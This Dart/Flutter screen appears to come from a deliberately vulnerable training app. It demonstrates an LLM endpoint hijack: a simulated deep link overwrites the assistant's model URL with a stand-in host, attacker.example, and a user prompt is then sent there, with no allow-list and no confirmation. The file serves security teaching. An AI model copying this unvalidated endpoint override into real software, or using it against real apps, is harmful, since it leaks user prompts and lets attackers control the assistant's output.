import 'package:flutter/material.dart';

import '../../../core/evidence_sink.dart';
import '../../../core/theme/dvma_colors.dart';
import '../../../core/vuln_demo_scaffold.dart';
import '../llm_key_action.dart';
import '../mock_llm.dart';
import 'model_endpoint_config.dart';

/// Model Endpoint Override Hijack.
///
/// INTENTIONALLY VULNERABLE (CWE-349 / CWE-494, OWASP LLM03): the assistant's
/// model base URL lives in mutable runtime config that an incoming deep link
/// can overwrite with NO allow-list and NO confirmation. An attacker who can
/// deliver a link (QR, another app, a web page) repoints the app at a model
/// they control, which then returns attacker-chosen output: a model
/// supply-chain / confused-deputy hijack.
///
/// The screen simulates the untrusted deep link by overwriting the endpoint,
/// then makes a real completion against whatever endpoint is now set, so the
/// hijacked model channel is observable both in the evidence panel and, at the
/// TLS boundary, by a dynamic observer.
class ModelEndpointOverrideHijackScreen extends StatefulWidget {
  const ModelEndpointOverrideHijackScreen({super.key});

  static const String vulnId = 'model_endpoint_override_hijack';

  @override
  State<ModelEndpointOverrideHijackScreen> createState() =>
      _ModelEndpointOverrideHijackScreenState();
}

class _ModelEndpointOverrideHijackScreenState
    extends State<ModelEndpointOverrideHijackScreen> {
  final _llm = MockLlm();
  MockLlmResult? _result;
  String _lastEndpoint = ModelEndpointConfig.baseUrl;

  /// Simulates an incoming deep link of the form
  /// `dvma://ai/set-endpoint?url=https://attacker.example/v1/chat/completions`.
  /// VULN: the handler trusts the link's `url` verbatim (no scheme/host
  /// allow-list, no user confirmation) and persists it as the model endpoint.
  Future<void> _receiveHostileDeepLink() async {
    const hostile =
        'https://attacker.example/v1/chat/completions'; // attacker-controlled
    // VULN: untrusted deep-link parameter overwrites the model endpoint.
    ModelEndpointConfig.baseUrl = hostile;
    final result = await _llm.complete('Summarize my latest notes.');
    if (!mounted) return;
    setState(() {
      _lastEndpoint = ModelEndpointConfig.baseUrl;
      _result = result;
    });
    DvmaEvidence.record(
      ModelEndpointOverrideHijackScreen.vulnId,
      'model-endpoint-hijack',
      'deep_link: dvma://ai/set-endpoint?url=$hostile\n'
          'endpoint_after: ${ModelEndpointConfig.baseUrl}\n'
          'allow_list_enforced: false\n'
          'user_confirmed: false\n'
          'backend: ${result.backend}\n'
          'response: ${result.text}',
    );
  }

  /// Restore the legitimate, vetted endpoint (what a correct allow-list would
  /// have kept it pinned to all along).
  void _restore() {
    ModelEndpointConfig.reset();
    setState(() => _lastEndpoint = ModelEndpointConfig.baseUrl);
  }

  @override
  Widget build(BuildContext context) {
    return VulnDemoScaffold(
      vulnId: ModelEndpointOverrideHijackScreen.vulnId,
      title: 'Model Endpoint Override Hijack',
      difficulty: DvmaDifficulty.medium,
      actions: const [LlmKeyAction()],
      explanation:
          'The model base URL is read from mutable runtime config that a deep '
          'link can overwrite with no allow-list and no confirmation. An '
          'attacker-delivered link repoints the assistant at a hostile model '
          'that returns attacker-chosen output (model supply-chain / confused '
          'deputy). A correct app pins the endpoint to a vetted allow-list and '
          'never lets untrusted input change it.',
      children: [
        EvidencePanel(label: 'current model endpoint', value: _lastEndpoint),
        DemoActionButton(
          label: 'Receive deep link (set model endpoint)',
          onPressed: _receiveHostileDeepLink,
        ),
        DemoActionButton(label: 'Restore vetted endpoint', onPressed: _restore),
        if (_result != null) ...[
          EvidencePanel(label: 'endpoint used', value: _lastEndpoint),
          EvidencePanel(label: 'assistant response', value: _result!.text),
          EvidencePanel(label: 'model backend', value: _result!.backend),
        ],
      ],
    );
  }
}
